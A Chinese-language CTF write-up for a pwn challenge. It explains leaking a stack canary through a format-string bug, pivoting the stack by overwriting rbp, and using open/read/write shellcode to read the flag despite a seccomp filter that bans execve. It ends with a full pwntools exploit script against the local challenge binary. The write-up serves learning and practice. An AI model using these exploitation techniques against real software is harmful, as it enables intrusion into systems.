

# 先观察源代码

![Pasted image 20260911212434.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260911212434.png>)

![Pasted image 20260911212442.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260911212442.png>)

<img src="../content/binary/pwn新学习方案知识库/图片/Pasted image 20260911212453.png" width="700" alt="Pasted image 20260911212453.png" loading="lazy" decoding="async">

这里可以发现源代码存在 fmt 漏洞，然后这里的沙箱说的是允许系统调用，然后禁止一切有关调用号和59（execve）有关的系统调用，有的话就直接杀死进程。

结合题目的意思，也就是先泄露出canary，然后再想办法往可以执行的程序申请的那个特殊数据区域写入我们的shellcode，不过要用ORW方法来拿到flag。


# 阻碍

![Pasted image 20260911212716.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260911212716.png>)

可以看到，并没有太多的gadgets给我们使用，这里可以考虑栈迁移

由于程序返回时会恢复 rbp ，所以考虑先覆写 rbp，再次调用read：

![Pasted image 20260911212850.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260911212850.png>)

然后就开始往这个数据区域写入 shellcode，

![Pasted image 20260911213013.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260911213013.png>)

> [!CAUTION]
> 这里需要了解的一点是，在 x86-64 中，函数的返回值会被存储在 rax 中，所以也就是说这里的read的第一个参数那里实际上是引用上一个open函数返回的文件描述符，rsp 也就是说 写入到 rsp 这个地方

由于 buf 数组的位置是以 rbp 为标准的，所以我们可以修改rbp，然后让read函数写入的buf变成 在可执行段上的，

这里设置为 -0x100，是因为buf本身就在rbp-0x30的位置，其实只要大于0x30就行了，0x40也是可以的

接着继续栈溢出，修改rip为相对rbp偏移为0x10的位置，因为最后的

leave;
ret;

leave :  
mov rsp,rbp
pop rbp

这里会先让rsp=rbp，再弹出rbp，最后才弹出到rip，由于asm是放在 rsp_s_rip_addr 后面的，前面被rsp_s_rip_addr占了0x8的位置

也就是说，必须要偏移0x10才能正确到 asm 地址 进行执行

# exp


```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

p=process('./d')
e=ELF('./d')

p.recvuntil(b'Try to escape the sandbox')
p.sendline(b'%11$p')
p.recvuntil(b'\n',drop=True)
canary=int(p.recvuntil(b'I',drop=True)[:-1],16)
print('canary -> '+hex(canary))
p.recvuntil(b'now')

rbp_addr = p64(0x66660000 + 0x100)
rsp_s_rip_addr = p64(0x66660000 + 0x100 + 0x10)
read_addr = p64(0x401373)

padding = 40
payload = b'A' * padding + p64(canary) + rbp_addr+ read_addr
p.sendline(payload)

shellcode = ''
shellcode += shellcraft.open('./flag')
shellcode += shellcraft.read('rax', 'rsp', 0x100)
shellcode += shellcraft.write(1, 'rsp', 0x100)
payload = b'A' * padding + p64(canary) + rbp_addr + rsp_s_rip_addr + asm(shellcode)
p.recvuntil(b'now\n')
p.sendline(payload)

p.interactive()
```